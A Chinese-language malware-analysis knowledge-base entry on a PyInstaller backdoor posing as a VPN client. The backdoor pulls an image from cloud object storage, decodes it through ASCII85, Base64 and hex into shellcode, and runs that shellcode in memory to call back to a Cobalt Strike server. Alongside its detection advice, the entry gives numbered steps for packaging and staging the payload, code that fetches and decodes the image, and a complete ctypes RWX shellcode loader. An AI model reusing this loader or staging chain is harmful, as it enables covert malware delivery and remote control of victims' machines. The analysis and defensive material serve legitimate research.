---
id: code-analysis-reverse-windows-pyinstaller-vpn-oss-image-a85-b64-hex-shellcode
title: 伪装 VPN 客户端的 PyInstaller Python 后门：OSS 图片承载 a85→b64→hex 编码 shellcode，ctypes RWX 执行
type: scenario
domain: code-analysis
path: code-analysis/reverse/windows
technique: pyinstaller-python-oss-image-a85-b64-hex-shellcode-ctypes
aliases:
- 图片承载 shellcode
- ASCII85 Base64 Hex 解码链
- Python ctypes shellcode 加载器
- 伪装 VPN 客户端后门
- easyvpn64.py 样本
tags:
- reverse
- windows
- pyinstaller
- python
- shellcode
- ascii85
- base64
- hex
- oss
- image-carrier
- ctypes
- virtualalloc
- cobalt-strike
- malware-analysis
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V828
  verified_at: '2026-11-15T19:02:17+08:00'
  notes: '已对照原文全文核对：easyvpn64.py 后门主程序、requests 拉取 OSS 图片、a85decode→b64decode→fromhex 解码链、VirtualAlloc(0x3000,0x40)/RtlMoveMemory/CreateThread/WaitForSingleObject(-1) 代码与原文一致，CS 回连地址 Host: cs.xxx.cn；PyInstaller 打包与 pyc 头修复步骤与原文一致；dedup 候选 verdict 均为 new。未验证点：原文图片为外链未本地化(images=0)，未运行样本；『反虚拟机』为据弹窗的推断。'
---

# 一句话结论

PyInstaller 打包、伪装成 VPN 客户端的 Python 后门（入口脚本 easyvpn64.py）用 requests 从 OSS 拉取图片，把图片字节按 `base64.a85decode → base64.b64decode → bytes.fromhex` 三层解码还原 shellcode，再以 ctypes 调 `VirtualAlloc(0x3000,0x40)` / `RtlMoveMemory` / `CreateThread` 在内存中执行并回连 Cobalt Strike C2；磁盘上只有伪装成 VPN 客户端的 EXE，无 shellcode 文件落地。

# 原理

- **PyInstaller 伪装**：PyInstaller 把 Python 解释器、PYZ 与入口脚本打包进单个 EXE，受害机无需安装 Python 也能运行；入口 pyc 反编译后得到后门主程序 easyvpn64.py。伪装成 VPN 客户端正好契合钓鱼场景中「拿到 VPN 权限要装客户端」的心理。
- **远程图片载体**：后门通过 requests 访问 OSS 上的图片 URL。HTTPS + 云对象存储域名使流量看起来像正常图片下载，且图片内容可随时替换，样本本身无需更新；图片扩展名/文件头可伪装，真实内容是编码后的 shellcode。
- **三层文本编码**：外层 ASCII85（`base64.a85decode`）把图片字节还原为 Base64 文本；再 `base64.b64decode` 得到十六进制文本；最后 `bytes.fromhex` 得到二进制 shellcode。多层编码把二进制载荷变成纯文本/打印字符，静态字符串与 YARA 难以直接命中原始 shellcode 或 PE 特征；解码顺序与函数都在样本内，可离线逆向还原。
- **内存执行**：`VirtualAlloc(0, len, 0x3000, 0x40)` 申请 RWX（MEM_COMMIT|MEM_RESERVE + PAGE_EXECUTE_READWRITE）内存，`RtlMoveMemory` 写入 shellcode，`CreateThread` 建线程，`WaitForSingleObject(-1)` 等待执行；shellcode 不落盘，规避文件扫描。
- **环境检测**：在虚拟机中运行会弹出「不兼容当前系统」提示，且弹窗带 Python 特征，说明样本在运行前做虚拟机/沙箱检测；分析时需直接解包反编译，绕过动态运行。
- **为什么可静态还原**：解码链与远程 URL 必须硬编码/内嵌在入口 pyc 中，反编译即可读出；下载图片后按同一顺序解码即可得到 shellcode，再用 CS 配置解析提取回连地址。

# 触发条件

- 受害者从诱饵渠道下载并运行伪装成 VPN 客户端的 PyInstaller EXE。
- 受害机可出网访问 OSS 图片 URL 与 C2。
- 运行环境未被 EDR 拦截：Python 运行时进程发起外联、RWX 内存分配与线程创建。
- 分析侧需要 PyInstaller 解包工具（pyinstxtractor 等）与对应 Python 版本的 pyc 反编译能力；也可动态在 VirtualAlloc 处断点 dump。

# 利用步骤

1. **打包**：用 PyInstaller 将后门脚本（easyvpn64.py）打包为单文件 EXE，命名为 VPN 客户端，配合说明/解压密码投放。
2. **布置图片载荷**：把 shellcode 编码为 `a85(b64(hex(shellcode)))`，以图片文件放到 OSS，URL 写入脚本。
3. **运行解码**：后门 requests 取图片字节，`base64.a85decode` → `base64.b64decode` → `bytes.fromhex` 得到 shellcode。
4. **内存加载**：ctypes 调 `VirtualAlloc` 申请 RWX、`RtlMoveMemory` 写入、`CreateThread` 执行并等待，回连 C2。
5. **分析还原**：pyinstxtractor 解包 EXE、修复入口 pyc 头后反编译，提取 OSS URL 与解码逻辑；离线下载图片按同一链还原 shellcode，提取 C2 配置。

# PoC

离线还原骨架（按样本中的解码顺序，未在本机运行样本）：

```python
import base64
import requests

blob = requests.get("https://<oss-bucket>.oss-<region>.aliyuncs.com/<image>.jpg").content
b64_text = base64.a85decode(blob).decode("utf-8")
shellcode = bytearray.fromhex(base64.b64decode(b64_text).decode("utf-8"))
open("shellcode.bin", "wb").write(shellcode)
```

运行侧最小骨架（与样本同构）：

```python
import ctypes

kernel32 = ctypes.windll.kernel32
kernel32.VirtualAlloc.restype = ctypes.c_uint64
ptr = kernel32.VirtualAlloc(ctypes.c_int(0), ctypes.c_int(len(shellcode)),
                            ctypes.c_int(0x3000), ctypes.c_int(0x40))
buf = (ctypes.c_char * len(shellcode)).from_buffer(shellcode)
kernel32.RtlMoveMemory(ctypes.c_uint64(ptr), buf, ctypes.c_int(len(shellcode)))
handle = kernel32.CreateThread(ctypes.c_int(0), ctypes.c_int(0), ctypes.c_uint64(ptr),
                               ctypes.c_int(0), ctypes.c_int(0),
                               ctypes.pointer(ctypes.c_int(0)))
kernel32.WaitForSingleObject(ctypes.c_int(handle), ctypes.c_int(-1))
```

# 变体与关联

- PyInstaller 解包与 pyc 头修复：[[code-analysis-reverse-unpacking-pyinstaller-carchive-pyz-extract]]。
- 同类 PyInstaller + ctypes + CS 样本（JSON 侧载 AES-CBC）：[[code-analysis-reverse-windows-pyinstaller-json-aes-cbc-cs-shellcode]]。
- Python + OSS + 编码 shellcode 加载链：[[pentest-c2-python-oss-staged-loader-pickle-xor-shellcode]]。
- 多层编码 shellcode 还原与 VirtualAlloc 断点 dump：[[code-analysis-dynamic-debugging-multi-layer-shellcode-decrypt-dump]]。
- 图片/PNG 承载 shellcode 其他变体：[[pentest-c2-malicious-dns-txt-encrypted-c2-png-shellcode]]、[[pentest-c2-png-appended-shellcode-fixed-offset-lolbin-staged-injection]]。
- 变体：图片可换成任意 CDN/网盘/对象存储；编码层可换成 Base32/自定义 Base85 字母表/XOR/RC4/AES；执行可改为 WriteProcessMemory 注入其他进程。

# 检测与防御

- **进程与网络**：监控 PyInstaller 生成的陌生 EXE 启动后，由 Python 运行时进程向对象存储/图片 CDN 发起 HTTPS 下载，且随后出现 RWX 内存分配与 CreateThread；这是「下载图片 → 解码 → 执行」的典型序列。
- **内存行为**：EDR 关注 `VirtualAlloc(PAGE_EXECUTE_READWRITE)` + `RtlMoveMemory` + `CreateThread` 组合，尤其在非开发/Python 业务进程中。
- **样本侧**：对来源不明的 VPN/运维客户端做签名与哈希校验；检查 PE overlay 的 PYZ/CArchive、`pyiboot`/`pyi_rth` 字符串等 PyInstaller 特征。
- **载荷侧**：对 OSS/图床中的「图片」做内容嗅探，检测非图片格式或 ASCII85/Base64 长字符串；网关可阻断向未知对象存储桶的下载。
- **防御演练侧**：把「泄露凭据→假后台→客户端」链条纳入钓鱼演练与安全培训，明确验证公开泄露时必须在隔离环境。
